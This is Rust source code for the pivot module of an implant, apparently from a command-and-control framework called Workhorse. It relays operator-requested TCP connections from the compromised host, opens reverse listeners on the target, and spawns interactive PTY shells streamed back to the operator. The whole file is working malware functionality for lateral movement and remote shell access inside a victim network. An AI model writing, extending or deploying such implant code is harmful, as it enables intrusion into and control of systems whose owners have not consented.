//! L3 pivot manager for Rust Workhorse (ported from Go pivot.go): TCP stream
//! forwarding, target-side reverse listeners (even implant-initiated stream
//! ids), PTY streams carried over the same credit-window flow control, and
//! the shared FRAME_TYPE_PIVOT outbound queue.

use std::collections::{HashMap, VecDeque};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use prost::Message;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::tcp::{OwnedReadHalf, OwnedWriteHalf};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{mpsc, Notify};
use tokio::task::AbortHandle;

use crate::pb;
use crate::pty::PtyHandle;
use crate::wire;

const MAX_PIVOT_STREAMS: usize = 64;
const PIVOT_SEND_BUFFER: usize = 256;
const MAX_PIVOT_OUTBOUND_BYTES: usize = 4 << 20;
const PIVOT_READ_BUFFER: usize = 32 * 1024;
const PIVOT_INITIAL_CREDIT: i64 = 64 << 10;
const PIVOT_CONNECT_TIMEOUT: Duration = Duration::from_secs(10);

struct OutboundState {
    frames: VecDeque<pb::Frame>,
    bytes: usize,
    seq: u64,
}

enum StreamKind {
    Tcp,
    Pty(Arc<PtyHandle>),
    Listener,
}

struct Stream {
    id: u32,
    pty: bool,
    kind: StreamKind,
    writer_tx: Option<mpsc::Sender<Option<Vec<u8>>>>,
    closed: AtomicBool,
    credit: Mutex<i64>,
    credit_notify: Notify,
    close_notify: Notify,
    aborts: Mutex<Vec<AbortHandle>>,
}

impl Stream {
    fn new(id: u32, pty: bool, kind: StreamKind, writer_tx: Option<mpsc::Sender<Option<Vec<u8>>>>) -> Arc<Self> {
        Arc::new(Self {
            id,
            pty,
            kind,
            writer_tx,
            closed: AtomicBool::new(false),
            credit: Mutex::new(PIVOT_INITIAL_CREDIT),
            credit_notify: Notify::new(),
            close_notify: Notify::new(),
            aborts: Mutex::new(Vec::new()),
        })
    }

    fn push_abort(&self, h: AbortHandle) {
        self.aborts.lock().unwrap().push(h);
    }

    fn add_credit(&self, n: i64) {
        if n <= 0 {
            return;
        }
        {
            let mut c = self.credit.lock().unwrap();
            *c = (*c + n).min(PIVOT_INITIAL_CREDIT);
        }
        self.credit_notify.notify_one();
    }

    async fn take_credit(&self, max: i64) -> Option<i64> {
        loop {
            if self.closed.load(Ordering::SeqCst) {
                return None;
            }
            {
                let mut c = self.credit.lock().unwrap();
                if *c > 0 {
                    let allowed = (*c).min(max);
                    *c -= allowed;
                    return Some(allowed);
                }
            }
            // notify_one stores a permit, so a credit/close wakeup between the
            // check above and this await is not lost.
            self.credit_notify.notified().await;
        }
    }

    fn mark_closed(&self) {
        self.closed.store(true, Ordering::SeqCst);
        self.credit_notify.notify_one();
        self.close_notify.notify_one();
    }
}

pub struct PivotManager {
    out: Mutex<OutboundState>,
    streams: Mutex<HashMap<u32, Arc<Stream>>>,
    next_ingress_id: Mutex<u32>,
}

fn join_host_port(host: &str, port: u32) -> String {
    if host.contains(':') && !host.starts_with('[') {
        format!("[{host}]:{port}")
    } else {
        format!("{host}:{port}")
    }
}

fn close_reset() -> pb::pivot_message::Body {
    pb::pivot_message::Body::Close(pb::PivotClose { half_close: false, is_reset: true })
}

fn open_result_err(msg: impl Into<String>) -> pb::pivot_message::Body {
    pb::pivot_message::Body::OpenResult(pb::PivotOpenResult {
        ok: false,
        error: msg.into(),
        ..Default::default()
    })
}

impl PivotManager {
    pub fn new() -> Self {
        Self {
            out: Mutex::new(OutboundState { frames: VecDeque::new(), bytes: 0, seq: 0 }),
            streams: Mutex::new(HashMap::new()),
            next_ingress_id: Mutex::new(2),
        }
    }

    pub fn enqueue(&self, stream_id: u32, body: pb::pivot_message::Body) -> Result<(), String> {
        let msg = pb::PivotMessage { body: Some(body) };
        let payload = msg.encode_to_vec();
        let mut out = self.out.lock().unwrap();
        if out.bytes + payload.len() > MAX_PIVOT_OUTBOUND_BYTES {
            return Err("pivot: outbound queue full".into());
        }
        out.seq += 1;
        let header = pb::FrameHeader {
            version: wire::FRAME_VERSION,
            r#type: pb::FrameType::Pivot as i32,
            priority: pb::FramePriority::Pivot as i32,
            stream_id: stream_id as u64,
            sequence: out.seq,
            task_id: String::new(),
            trace: None,
            payload_size: payload.len() as u32,
            flags: 0,
        };
        out.bytes += payload.len();
        out.frames.push_back(pb::Frame { header: Some(header), payload });
        drop(out);
        crate::wake::notify();
        Ok(())
    }

    pub fn drain_outbound(&self, max_frames: usize, max_bytes: usize) -> Vec<pb::Frame> {
        let max_frames = if max_frames == 0 { 32 } else { max_frames };
        let max_bytes = if max_bytes == 0 { 256 << 10 } else { max_bytes };
        let mut out = self.out.lock().unwrap();
        let mut frames = Vec::new();
        let mut bytes = 0usize;
        while frames.len() < max_frames {
            let Some(front) = out.frames.front() else { break };
            let len = front.payload.len();
            if bytes > 0 && bytes + len > max_bytes {
                break;
            }
            let Some(f) = out.frames.pop_front() else { break };
            bytes += len;
            frames.push(f);
        }
        out.bytes = out.bytes.saturating_sub(bytes);
        frames
    }

    pub fn active(&self) -> usize {
        self.streams.lock().unwrap().len()
    }

    pub fn pty_active(&self) -> usize {
        self.streams.lock().unwrap().values().filter(|s| s.pty).count()
    }

    pub fn pending(&self) -> bool {
        !self.out.lock().unwrap().frames.is_empty()
    }

    pub fn handle_frame(self: &Arc<Self>, frame: pb::Frame) {
        let Some(header) = frame.header.as_ref() else { return };
        let stream_id = header.stream_id as u32;
        let Ok(msg) = pb::PivotMessage::decode(frame.payload.as_slice()) else {
            eprintln!("bad pivot frame");
            return;
        };
        let existing = self.streams.lock().unwrap().get(&stream_id).cloned();
        match msg.body {
            Some(pb::pivot_message::Body::Open(open)) => {
                let proto = open.protocol.trim().to_ascii_lowercase();
                match proto.as_str() {
                    "pty" => {
                        let mgr = self.clone();
                        tokio::spawn(async move { mgr.open_pty_stream(stream_id, open).await; });
                    }
                    "reverse" => {
                        let mgr = self.clone();
                        tokio::spawn(async move { mgr.open_reverse_listener(stream_id, open).await; });
                    }
                    _ => {
                        let mgr = self.clone();
                        let host = open.host.clone();
                        let port = open.port;
                        tokio::spawn(async move { mgr.open_stream(stream_id, host, port).await; });
                    }
                }
            }
            Some(pb::pivot_message::Body::PtyResize(rs)) => {
                if let Some(s) = existing {
                    if let StreamKind::Pty(h) = &s.kind {
                        if let Err(e) = h.resize(rs.cols, rs.rows) {
                            eprintln!("implant pty resize failed stream={stream_id} err={e}");
                        }
                    }
                }
            }
            Some(pb::pivot_message::Body::Data(d)) => {
                let Some(s) = existing else { return };
                if matches!(s.kind, StreamKind::Listener) {
                    return;
                }
                if let Some(tx) = &s.writer_tx {
                    match tx.try_send(Some(d.data)) {
                        Ok(()) => {}
                        Err(mpsc::error::TrySendError::Full(_)) => self.reset_stream(stream_id),
                        Err(mpsc::error::TrySendError::Closed(_)) => {}
                    }
                }
            }
            Some(pb::pivot_message::Body::Credit(c)) => {
                if let Some(s) = existing {
                    s.add_credit(c.credit_bytes as i64);
                }
            }
            Some(pb::pivot_message::Body::Close(close)) => {
                let Some(s) = existing else { return };
                if matches!(s.kind, StreamKind::Listener) {
                    self.close_stream(stream_id);
                    return;
                }
                if close.is_reset {
                    self.reset_stream(stream_id);
                    return;
                }
                if let Some(tx) = &s.writer_tx {
                    match tx.try_send(None) {
                        Ok(()) => {}
                        Err(mpsc::error::TrySendError::Full(_)) => self.reset_stream(stream_id),
                        Err(mpsc::error::TrySendError::Closed(_)) => {}
                    }
                }
            }
            Some(pb::pivot_message::Body::OpenResult(_)) | None => {}
        }
    }

    fn precheck_open(&self, id: u32) -> bool {
        let (exists, full) = {
            let streams = self.streams.lock().unwrap();
            (streams.contains_key(&id), streams.len() >= MAX_PIVOT_STREAMS)
        };
        if exists {
            return false;
        }
        if full {
            let _ = self.enqueue(id, open_result_err("stream limit reached"));
            return false;
        }
        true
    }

    async fn open_stream(self: &Arc<Self>, id: u32, host: String, port: u32) {
        if !self.precheck_open(id) {
            return;
        }
        let address = join_host_port(host.trim(), port);
        match tokio::time::timeout(PIVOT_CONNECT_TIMEOUT, TcpStream::connect(&address)).await {
            Ok(Ok(conn)) => {
                eprintln!("implant pivot opened stream={id} address={address}");
                self.register_tcp_stream(id, conn, pb::PivotOpenResult { ok: true, ..Default::default() });
            }
            Ok(Err(e)) => {
                let _ = self.enqueue(id, open_result_err(e.to_string()));
            }
            Err(_) => {
                let _ = self.enqueue(id, open_result_err("i/o timeout"));
            }
        }
    }

    async fn open_reverse_listener(self: &Arc<Self>, id: u32, open: pb::PivotOpen) {
        if !self.precheck_open(id) {
            return;
        }
        let mut bind_host = open.host.trim().to_string();
        if bind_host.is_empty() {
            bind_host = "127.0.0.1".into();
        }
        let port = open.port;
        if port == 0
            || port > 65535
            || bind_host.contains('\0')
            || bind_host.contains('\r')
            || bind_host.contains('\n')
        {
            let _ = self.enqueue(id, open_result_err("reverse bind host/port invalid"));
            return;
        }
        let addr = join_host_port(&bind_host, port);
        let ln = match TcpListener::bind(&addr).await {
            Ok(l) => l,
            Err(e) => {
                let _ = self.enqueue(id, open_result_err(e.to_string()));
                return;
            }
        };
        let local = ln.local_addr().map(|a| a.to_string()).unwrap_or_else(|_| addr.clone());
        let stream = {
            let mut streams = self.streams.lock().unwrap();
            if streams.contains_key(&id) || streams.len() >= MAX_PIVOT_STREAMS {
                drop(streams);
                let _ = self.enqueue(id, open_result_err("stream limit reached"));
                return;
            }
            let s = Stream::new(id, false, StreamKind::Listener, None);
            streams.insert(id, s.clone());
            s
        };
        eprintln!("implant reverse listener opened stream={id} address={local}");
        if self
            .enqueue(
                id,
                pb::pivot_message::Body::OpenResult(pb::PivotOpenResult { ok: true, ..Default::default() }),
            )
            .is_err()
        {
            self.close_stream(id);
            return;
        }
        let listener = Arc::new(ln);
        let mgr = self.clone();
        let lstream = stream.clone();
        let handle = tokio::spawn(async move {
            mgr.accept_reverse_loop(listener, lstream, id).await;
        });
        stream.push_abort(handle.abort_handle());
    }

    async fn accept_reverse_loop(
        self: Arc<Self>,
        listener: Arc<TcpListener>,
        stream: Arc<Stream>,
        listener_id: u32,
    ) {
        loop {
            if stream.closed.load(Ordering::SeqCst) {
                return;
            }
            tokio::select! {
                _ = stream.close_notify.notified() => return,
                res = listener.accept() => {
                    match res {
                        Ok((conn, peer)) => {
                            let peer_str = peer.to_string();
                            let Some(new_id) = self.alloc_ingress_stream_id() else {
                                drop(conn);
                                continue;
                            };
                            eprintln!("implant reverse connection accepted listener={listener_id} stream={new_id} peer={peer_str}");
                            self.register_tcp_stream(
                                new_id,
                                conn,
                                pb::PivotOpenResult {
                                    ok: true,
                                    peer: peer_str,
                                    parent_stream_id: listener_id,
                                    ..Default::default()
                                },
                            );
                        }
                        Err(_) => {
                            if !stream.closed.load(Ordering::SeqCst) {
                                let _ = self.enqueue(listener_id, close_reset());
                                self.close_stream(listener_id);
                            }
                            return;
                        }
                    }
                }
            }
        }
    }

    fn alloc_ingress_stream_id(&self) -> Option<u32> {
        let mut next_lock = self.next_ingress_id.lock().unwrap();
        let streams = self.streams.lock().unwrap();
        if streams.len() >= MAX_PIVOT_STREAMS {
            return None;
        }
        let mut next = *next_lock;
        if next < 2 || next % 2 != 0 {
            next = 2;
        }
        for _ in 0..(MAX_PIVOT_STREAMS + 1) {
            let id = next;
            next = next.wrapping_add(2);
            if next < 2 || next > 0xffff_fffc {
                next = 2;
            }
            if !streams.contains_key(&id) {
                *next_lock = next;
                return Some(id);
            }
        }
        None
    }

    fn register_tcp_stream(self: &Arc<Self>, id: u32, conn: TcpStream, result: pb::PivotOpenResult) {
        let (rd, wr) = conn.into_split();
        let (tx, rx) = mpsc::channel::<Option<Vec<u8>>>(PIVOT_SEND_BUFFER);
        let (stream, rd, wr, rx) = {
            let mut streams = self.streams.lock().unwrap();
            if streams.contains_key(&id) {
                return;
            }
            let s = Stream::new(id, false, StreamKind::Tcp, Some(tx));
            streams.insert(id, s.clone());
            (s, rd, wr, rx)
        };
        if self.enqueue(id, pb::pivot_message::Body::OpenResult(result)).is_err() {
            self.close_stream(id);
            return;
        }
        eprintln!("implant pivot stream ready stream={id}");
        let reader = tokio::spawn(tcp_reader(self.clone(), stream.clone(), rd));
        let writer = tokio::spawn(tcp_writer(self.clone(), stream.clone(), wr, rx));
        stream.push_abort(reader.abort_handle());
        stream.push_abort(writer.abort_handle());
    }

    async fn open_pty_stream(self: &Arc<Self>, id: u32, open: pb::PivotOpen) {
        if !self.precheck_open(id) {
            return;
        }
        match crate::pty::open(&open) {
            Ok((handle, meta)) => {
                let handle = Arc::new(handle);
                let (tx, rx) = mpsc::channel::<Option<Vec<u8>>>(PIVOT_SEND_BUFFER);
                let stream = {
                    let mut streams = self.streams.lock().unwrap();
                    if streams.contains_key(&id) {
                        return;
                    }
                    if streams.len() >= MAX_PIVOT_STREAMS {
                        drop(streams);
                        handle.close();
                        let _ = self.enqueue(id, open_result_err("stream limit reached"));
                        return;
                    }
                    let s = Stream::new(id, true, StreamKind::Pty(handle.clone()), Some(tx));
                    streams.insert(id, s.clone());
                    s
                };
                eprintln!("implant pty opened stream={id} shell={} pid={}", meta.shell, meta.pid);
                if self
                    .enqueue(
                        id,
                        pb::pivot_message::Body::OpenResult(pb::PivotOpenResult {
                            ok: true,
                            pid: meta.pid,
                            shell: meta.shell,
                            ..Default::default()
                        }),
                    )
                    .is_err()
                {
                    self.close_stream(id);
                    return;
                }
                let reader = tokio::spawn(pty_reader(self.clone(), stream.clone(), handle.clone()));
                let writer = tokio::spawn(pty_writer(self.clone(), stream.clone(), handle, rx));
                stream.push_abort(reader.abort_handle());
                stream.push_abort(writer.abort_handle());
            }
            Err(err) => {
                let _ = self.enqueue(id, open_result_err(err));
            }
        }
    }

    pub fn reset_stream(&self, id: u32) {
        let _ = self.enqueue(id, close_reset());
        self.close_stream(id);
    }

    pub fn close_stream(&self, id: u32) {
        let s = self.streams.lock().unwrap().remove(&id);
        if let Some(s) = s {
            s.mark_closed();
            if let StreamKind::Pty(h) = &s.kind {
                h.close();
            }
            let aborts: Vec<AbortHandle> = s.aborts.lock().unwrap().drain(..).collect();
            for h in aborts {
                h.abort();
            }
        }
    }

    pub fn close_all(&self) {
        let streams: Vec<Arc<Stream>> = {
            let mut map = self.streams.lock().unwrap();
            map.drain().map(|(_, s)| s).collect()
        };
        {
            let mut out = self.out.lock().unwrap();
            out.frames.clear();
            out.bytes = 0;
        }
        for s in streams {
            s.mark_closed();
            if let StreamKind::Pty(h) = &s.kind {
                h.close();
            }
            let aborts: Vec<AbortHandle> = s.aborts.lock().unwrap().drain(..).collect();
            for h in aborts {
                h.abort();
            }
        }
    }
}

impl Default for PivotManager {
    fn default() -> Self {
        Self::new()
    }
}

async fn tcp_reader(mgr: Arc<PivotManager>, stream: Arc<Stream>, mut rd: OwnedReadHalf) {
    let mut buf = vec![0u8; PIVOT_READ_BUFFER];
    loop {
        let Some(allowed) = stream.take_credit(buf.len() as i64).await else { return };
        let max = allowed as usize;
        match rd.read(&mut buf[..max]).await {
            Ok(0) => {
                let _ = mgr.enqueue(
                    stream.id,
                    pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
                );
                mgr.close_stream(stream.id);
                return;
            }
            Ok(n) => {
                if n < max {
                    stream.add_credit((max - n) as i64);
                }
                if mgr
                    .enqueue(
                        stream.id,
                        pb::pivot_message::Body::Data(pb::PivotData { data: buf[..n].to_vec() }),
                    )
                    .is_err()
                {
                    mgr.reset_stream(stream.id);
                    return;
                }
            }
            Err(_) => {
                mgr.reset_stream(stream.id);
                return;
            }
        }
    }
}

async fn tcp_writer(
    mgr: Arc<PivotManager>,
    stream: Arc<Stream>,
    mut wr: OwnedWriteHalf,
    mut rx: mpsc::Receiver<Option<Vec<u8>>>,
) {
    while let Some(item) = rx.recv().await {
        match item {
            None => {
                let _ = wr.shutdown().await;
            }
            Some(data) => {
                if wr.write_all(&data).await.is_err() {
                    mgr.reset_stream(stream.id);
                    return;
                }
                if mgr
                    .enqueue(
                        stream.id,
                        pb::pivot_message::Body::Credit(pb::PivotCredit { credit_bytes: data.len() as u32 }),
                    )
                    .is_err()
                {
                    mgr.reset_stream(stream.id);
                    return;
                }
            }
        }
    }
}

async fn pty_reader(mgr: Arc<PivotManager>, stream: Arc<Stream>, handle: Arc<PtyHandle>) {
    loop {
        let Some(allowed) = stream.take_credit(PIVOT_READ_BUFFER as i64).await else { return };
        let max = allowed as usize;
        let mut chunk = vec![0u8; max];
        let h = handle.clone();
        let res = tokio::task::spawn_blocking(move || {
            let r = h.read(&mut chunk);
            (chunk, r)
        })
        .await;
        let Ok((chunk, r)) = res else {
            let _ = mgr.enqueue(
                stream.id,
                pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
            );
            mgr.close_stream(stream.id);
            return;
        };
        match r {
            Ok(0) => {
                let _ = mgr.enqueue(
                    stream.id,
                    pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
                );
                mgr.close_stream(stream.id);
                return;
            }
            Ok(n) => {
                if n < max {
                    stream.add_credit((max - n) as i64);
                }
                if n > 0
                    && mgr
                        .enqueue(
                            stream.id,
                            pb::pivot_message::Body::Data(pb::PivotData { data: chunk[..n].to_vec() }),
                        )
                        .is_err()
                {
                    mgr.reset_stream(stream.id);
                    return;
                }
            }
            Err(_) => {
                // PTY read errors are treated as EOF so the operator terminal
                // receives a clean half-close instead of a reset.
                let _ = mgr.enqueue(
                    stream.id,
                    pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
                );
                mgr.close_stream(stream.id);
                return;
            }
        }
    }
}

async fn pty_writer(
    mgr: Arc<PivotManager>,
    stream: Arc<Stream>,
    handle: Arc<PtyHandle>,
    mut rx: mpsc::Receiver<Option<Vec<u8>>>,
) {
    while let Some(item) = rx.recv().await {
        match item {
            None => {}
            Some(data) => {
                let len = data.len();
                let h = handle.clone();
                let r = tokio::task::spawn_blocking(move || h.write(&data)).await;
                match r {
                    Ok(Ok(())) => {
                        if mgr
                            .enqueue(
                                stream.id,
                                pb::pivot_message::Body::Credit(pb::PivotCredit { credit_bytes: len as u32 }),
                            )
                            .is_err()
                        {
                            mgr.reset_stream(stream.id);
                            return;
                        }
                    }
                    _ => {
                        mgr.reset_stream(stream.id);
                        return;
                    }
                }
            }
        }
    }
}
